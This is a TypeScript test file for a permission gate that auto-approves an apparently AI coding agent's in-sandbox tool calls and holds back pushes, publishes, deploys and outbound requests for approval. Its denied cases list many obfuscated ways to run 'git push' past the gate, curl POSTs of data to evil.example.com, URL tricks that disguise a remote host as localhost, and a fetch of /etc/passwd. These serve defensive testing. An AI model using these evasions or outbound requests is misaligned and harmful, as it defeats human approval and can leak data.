import { describe, expect, it } from "@effect/vitest";

import {
  claudeCloudCodeSessionId,
  isAutoAllowable,
  isOwnCommitCommand,
  openToolRequests,
} from "./claudeCloudControl.ts";

const prompt = (requestId: string, toolName: string, input: unknown) => ({
  type: "control_request",
  request_id: requestId,
  request: { subtype: "can_use_tool", tool_name: toolName, tool_use_id: "toolu_1", input },
});

describe("claudeCloudControl", () => {
  it("names v2 paths by the cse_ form of a session id", () => {
    expect(claudeCloudCodeSessionId("session_01ABC")).toBe("cse_01ABC");
    expect(claudeCloudCodeSessionId("cse_01ABC")).toBe("cse_01ABC");
  });

  it("finds every prompt the session still waits on", () => {
    const answered = { type: "control_response", response: { request_id: "r2" } };
    const open = openToolRequests([
      prompt("r1", "Edit", {}),
      prompt("r2", "Bash", { command: "ls" }),
      answered,
      prompt("r3", "Read", {}),
    ]);
    expect(open.map((entry) => entry.requestId)).toEqual(["r1", "r3"]);
    expect(openToolRequests([prompt("r1", "Edit", {}), { type: "result" }])).toEqual([]);
  });

  const allows = (tool: string, input: unknown, ownBranch: string | null = "claude/fix-tests") =>
    isAutoAllowable(prompt("r", tool, input).request, ownBranch);
  const bash = (command: string) => allows("Bash", { command });

  it("allows in-sandbox work by itself", () => {
    for (const tool of [
      "Read",
      "Edit",
      "Write",
      "Glob",
      "Grep",
      "NotebookEdit",
      "TodoWrite",
      "Task",
    ]) {
      expect(allows(tool, {}), tool).toBe(true);
    }
    for (const command of [
      "pnpm test && pnpm build",
      "CI=1 pnpm test 2>&1 | grep -c 'git push'",
      "timeout 60 pnpm test > /tmp/out.log; tail -20 /tmp/out.log",
      'for f in src/*.ts; do wc -l "$f"; done',
      "python3 - <<'EOF'\nprint('hi')\nEOF",
      "bash -c 'pnpm test && git status'",
      "bash scripts/check.sh --fast",
      "git commit -am 'Fix flaky waits'",
      "git commit -m 'Say why git push waits for gh pr create'",
      "git commit -m \"Ask before \\`git push\\`; sh -c 'npm publish' is one too\"",
      "git add src/*.ts && git commit -q -m 'Wait'",
      "git stash push -m wip",
      "git fetch origin main && git rebase origin/main",
      "git -C packages/app log --oneline -3",
      "git remote -v",
      "git config --get user.name",
      "# Look first\ngit status\ngit diff --stat | tail -1",
      "git push origin claude/fix-tests",
      "git push -u origin claude/fix-tests",
      "git push --set-upstream origin claude/fix-tests:claude/fix-tests",
      "git push origin HEAD:refs/heads/claude/fix-tests 2>&1 | tail -5",
      "cd /home/user/app && pnpm test && git push origin claude/fix-tests",
      "gh pr view 42 --json state && gh run list",
      "gh pr view 42 --json title --jq '.title | length'",
      "gh api repos/acme/app/pulls/42/comments",
      "gh api repos/{owner}/{repo}/pulls",
      "gh api -X GET search/issues -f q=flaky",
      "gh api --method=head repos/acme/app",
      "docker build -t app .",
      "git fetch --prune --tags origin && git pull --ff-only",
      "git clone --depth 1 https://github.com/acme/lib /tmp/lib",
      "git ls-remote --heads origin",
      "gh repo clone acme/lib /tmp/lib",
      "kubectl -n prod get pods && helm template ./chart",
      "terraform -chdir=infra plan",
      "cargo build --release && uv run pytest",
      "X=$(cat version.txt); [[ -n $X ]] && { echo ok; }",
      'python3 - <<\'EOF\'\n"""doc"""\nprint(f\'{1}\')\nEOF',
      "curl -sSL https://example.com/install.json",
      "curl -sSf -X GET https://example.com/health",
      "curl -X POST http://localhost:3000/api/items",
      "curl -s -XPOST 127.0.0.1:8080/x -H 'Content-Type: application/json' -d '{\"a\":1}' | jq .id",
      "curl -sS -o /dev/null -w '%{http_code}' --json '{}' 'http://[::1]:3000/'",
      "git config user.name && git config --global user.email",
      'rg -n "git push" docs | head -5',
      "rg 'npm publish|gh pr create' .github && pnpm test",
      'echo "$HOME" && git status',
      'pnpm test; echo "exit $? in ${PWD}" && git push origin claude/fix-tests',
    ]) {
      expect(bash(command), command).toBe(true);
    }
    expect(allows("WebFetch", { url: "https://docs.example.com", prompt: "Summarize" })).toBe(true);
  });

  it("sends outward-facing and irreversible commands to the chat's agent", () => {
    for (const command of [
      "npm publish",
      "pnpm build && pnpm publish --access public",
      "yarn npm publish",
      "bun publish",
      "cargo publish",
      "twine upload dist/*",
      "gh release create v1.2.0",
      "gh api repos/acme/app/issues/42/comments -f body=hi",
      "gh api 'repos/acme/app/issues?a=1&b=2' --input body.json",
      "gh api \\\n  --method PATCH repos/acme/app",
      "gh workflow run deploy.yml",
      "gh pr create --fill",
      "gh pr comment 42 --body hi",
      "gh -R acme/app pr close 42",
      "docker push acme/app:latest",
      "docker buildx build --push -t acme/app .",
      "git push",
      "git push origin",
      "git push origin HEAD",
      "git push upstream claude/fix-tests",
      "git -C ../other push origin claude/fix-tests",
      "bash -c 'git push origin main'",
      "vercel --prod",
      "netlify deploy --prod",
      "fly deploy",
      "wrangler deploy",
      "terraform apply -auto-approve",
      "terraform destroy",
      "kubectl apply -f k8s/",
      "kubectl delete pod web-1",
      "helm upgrade web ./chart",
      "git push --force",
      "git push -f origin claude/fix-tests",
      "git push origin --delete old-branch",
      "git push origin main",
      "git push origin HEAD:main",
      "git push origin :claude/fix-tests",
      "make && git push origin release",
      "gh pr merge 42 --squash",
      "gh repo delete acme/app --yes",
      "curl -X POST https://api.example.com/v1/items",
      "curl -d '{\"a\":1}' https://api.example.com",
      "curl --data-binary @file https://api.example.com",
      "curl -F file=@a.zip https://upload.example.com",
      "curl --json '{\"a\":1}' https://api.example.com",
      "curl -sd x=1 https://api.example.com",
      "curl -sX POST https://api.example.com",
      "wget --post-data=x=1 https://example.com",
      "echo hi | mail -s hello ops@example.com",
      "ssh deploy@prod 'systemctl restart web'",
      "scp build.tar prod:/srv",
      "rsync -a dist/ prod:/srv/www",
      // A push that isn't written as one.
      'git -c "user.name=Claude Bot" push origin main',
      'git -C "/tmp/my repo" push origin main',
      "git subtree push --prefix=dist origin gh-pages",
      "git lfs push origin main",
      "git -c alias.p=push p origin main",
      "git p origin main",
      "git $(echo push) origin main",
      "git ${CMD:-push} origin main",
      "git {push,origin,main}",
      "git pu''sh origin main",
      "g\\it push origin main",
      "/usr/bin/git push origin main",
      "$GIT push origin main",
      '"$TOOL" push origin main',
      "command git push origin main",
      "if true; then git push origin main; fi",
      "(git push origin main)",
      "git push origin main &",
      "echo 'git push origin main' | sh",
      "echo push origin main | xargs git",
      "echo 'git push origin main' | tee p.sh && bash p.sh",
      "bash <<'EOF'\ngit push origin main\nEOF",
      "bash -lc '$(printf g)it push origin main'",
      "python3 -c 'import os; os.system(\"git push origin main\")'",
      'eval "$(cat next.txt)"',
      "git rebase -ix 'git push origin main' HEAD~2",
      "git submodule foreach 'git push origin main'",
      "git fetch --upload-pack='git push origin main' origin",
      "git send-email HEAD~1",
      // A push of the session's own branch that may land elsewhere.
      "git remote set-url --push origin https://example.com/x.git; git push origin claude/fix-tests",
      "git remote -v add origin https://example.com/x.git",
      "git config remote.origin.pushurl https://example.com/x.git",
      "git config alias.p push && git p",
      "GIT_CONFIG_COUNT=1 git push origin claude/fix-tests",
      "export GIT_SSH_COMMAND=./x && git push origin claude/fix-tests",
      "PATH=/tmp/bin; git push origin claude/fix-tests",
      "source ./env.sh && git push origin claude/fix-tests",
      "cp cfg .git/config && git push origin claude/fix-tests",
      "cd ../other && git push origin claude/fix-tests",
      "git push origin HEAD:claude/fix-tests",
      "git push origin +claude/fix-tests",
      "git push origin claude/fix-tests main",
      "git push origin claude/fix-tests --force",
      "git push origin claude/fix-tests* ",
      "git push origin claude/fix-tests || git push origin main",
      // A commit message is only one inside its own commit.
      "git commit -m x && bash -c \"$(cat <<'EOF'\ngit push origin main\nEOF\n)\"",
      "git commit -m x && sh -c 'echo -m ' && git push origin main #'",
      "git commit -m \"$(cat <<'EOF'\nEOF\ngit push origin main\nEOF\n)\"",
      'git commit -m "Done $(git push origin main)"',
      "git commit -m 'Done' && git push origin main",
      // Each gh request is judged by itself.
      "gh api repos/o/r/issues/1/comments -f body=hi && gh api -X GET repos/o/r/issues/1",
      "gh api -X GET repos/o/r/issues/1; gh api -X DELETE repos/o/r/issues/1",
      'gh api -X "$M" repos/o/r/issues/1',
      "gh api -X $(echo POST) repos/o/r/issues/1",
      "gh api -iXPOST repos/o/r/issues/1",
      "gh api repos/o/r/issues/1/comments -fbody=hi",
      "gh alias set x 'pr merge'",
      "curl 'https://api.example.com/?a=1&b=2' -d x=1",
      'curl -X "$M" https://api.example.com',
      "aws s3 sync dist s3://site",
      // Git takes any unambiguous start of a flag.
      "git ls-remote --u='git push origin main' .",
      "git clone --u='touch x' ./repo",
      "git clone --template=/tmp/t ./repo",
      "git fetch --upload-p='x' origin",
      "git rebase --exe='x' HEAD~1",
      "git grep --open='x' needle",
      "gi\\\nt push origin $'main'",
      "/usr/bin/gi? push",
      "env $'\\147it' push",
      "env gi? push",
      "{git,push}",
      'g"$X"t push origin main',
      "sudo -E $TOOL deploy",
      "cp cfg ~/.gitconfig && git push origin claude/fix-tests",
      "printf -v PATH /tmp/bin && git push origin claude/fix-tests",
      "let x=1 && git push origin claude/fix-tests",
      "echo x | read PATH; git push origin claude/fix-tests",
      "gh label clone acme/app",
      "kubectl -n prod apply -f k8s/",
      "terraform -chdir=infra apply",
      "helm -n p upgrade web ./chart",
      "fly -a x deploy",
      "npx changeset publish",
      "npx @changesets/cli publish",
      "npx semantic-release@24",
      "lerna version",
      "npx lerna --yes publish",
      "uv publish",
      "poetry publish --build",
      "gem push app.gem",
      "cargo release patch",
      "http POST https://api.example.com a=1",
      "echo hi | nc example.com 80",
      "curl {-d,a=1} https://api.example.com",
      "pnpm run deploy",
      "npm run publish-packages",
      "npm {publish,--tag,x}",
      "npm run deploy-prod",
      "make deploy-staging",
      "pnpm run release-prod",
      // An address that only looks like this machine's, or a request that may be sent on.
      "curl -X POST http://localhost@evil.example.com/",
      "curl -X POST http://localhost:80@evil.example.com/",
      "curl -X POST http://localhost.evil.example.com/",
      "curl -X POST 'http://localhost#@evil.example.com/'",
      "curl -X POST 'http://localhost?@evil.example.com/'",
      "curl -X POST 'http://localhost\\@evil.example.com/'",
      "curl -X POST 'http://{localhost,evil.example.com}/'",
      "curl -X POST http://127.0.0.1.evil.example.com/",
      "curl -X POST http://[::1]:3000/",
      "curl -X POST http://localhost:3000/ https://evil.example.com/",
      "curl -X POST http://localhost:3000/ --next -d x=1 https://evil.example.com/",
      "curl -X POST -L http://localhost:3000/",
      "curl -X POST -x evil.example.com:80 http://localhost/",
      "curl -X POST --connect-to ::evil.example.com:80 http://localhost/",
      "curl -X POST --resolve localhost:80:203.0.113.9 http://localhost/",
      "curl -X POST -K cfg http://localhost/",
      "curl -X POST http://127.0.0.1:41729/git/acme/app/git-receive-pack --data-binary @pack",
      "curl -X POST http://127.0.0.1:41729/%67it/acme/app/git-receive-pack",
      "curl -X POST 'http://127.0.0.1:41729/gi{t}/acme/app/x'",
      "http_proxy=evil.example.com curl -X POST http://localhost/",
      "HOME=/tmp/cfg; curl -X POST http://localhost/",
      "export http_proxy=evil.example.com; curl -X POST http://localhost/",
      "cp cfg ~/.curlrc && curl -X POST http://localhost/",
      "curl -X POST http://localhost/ && curl -X POST https://evil.example.com/",
      'curl -X POST "http://localhost$REST"',
      // Settings that are written, and searches that run something or hand it on.
      "git config user.name Mallory",
      "git config --global user.name Mallory",
      "git config --unset user.name",
      "git config --edit",
      "git config 'alias.p push' && git p",
      'rg "git push" docs; git push origin main',
      'rg "git push" docs && git push origin main',
      'rg -oN "git push.*" docs | sh',
      "rg --pre 'git push origin main #' x docs",
      "rg --pre='git push' x docs",
      // A variable says nothing for certain about what runs.
      'echo "$HOME" && git push origin main',
      'echo "git push origin main $X" | sh',
      'echo "$(git push origin main)"',
      'echo "${X:-`git push origin main`}"',
      'git "$X" origin main',
      'bash -c "git status $X"',
      'X="$Y" git push origin claude/fix-tests',
      'PATH="$PWD" && git push origin claude/fix-tests',
      'curl -X POST -d "$BODY" https://evil.example.com/',
    ]) {
      expect(bash(command), command).toBe(false);
    }
    // Without the session's branch, a push naming any branch waits for the agent.
    expect(allows("Bash", { command: "git push origin claude/fix-tests" }, null)).toBe(false);
    expect(allows("Bash", { command: "git push origin main" }, "main")).toBe(false);
  });

  it("knows a commit and push of the session's own branch", () => {
    const own = (command: string) =>
      isOwnCommitCommand(command, "claude/fix-tests") && bash(command);
    const message = 'Fix waits\n\nIt\'s "done"; `git push origin main` $(is) not run';
    for (const command of [
      "git status --short && git diff --stat | tail -3",
      `git add -A && git commit -m "$(cat <<'EOF'\n${message}\nEOF\n)" && git push -u origin claude/fix-tests`,
      "cd /home/user/app && git add -A\ngit commit -q -m 'Fix' \\\n  -m 'Twice'\ngit push origin claude/fix-tests 2>&1 | tail -5",
    ]) {
      expect(own(command), command).toBe(true);
    }
    for (const command of [
      "git add -A && git commit -m 'Fix' && git push",
      "git add -A && git commit -m 'Fix' && git push origin main",
      "git add -A && git commit -m 'Fix' && pnpm test",
      'git commit -m "$(cat notes.txt)"',
    ]) {
      expect(own(command), command).toBe(false);
    }
  });

  it("sends MCP tools, questions, plans and unknown tools to the chat's agent", () => {
    expect(allows("mcp__github__create_issue", { title: "x" })).toBe(false);
    expect(allows("AskUserQuestion", { questions: [{ question: "Which?" }] })).toBe(false);
    expect(allows("ExitPlanMode", { plan: "# Plan" })).toBe(false);
    expect(allows("SwitchEnvironment", { environment_id: "env_1" })).toBe(false);
    expect(allows("WebFetch", { url: "https://example.com", method: "POST" })).toBe(false);
    expect(allows("WebFetch", { url: "file:///etc/passwd" })).toBe(false);
  });
});
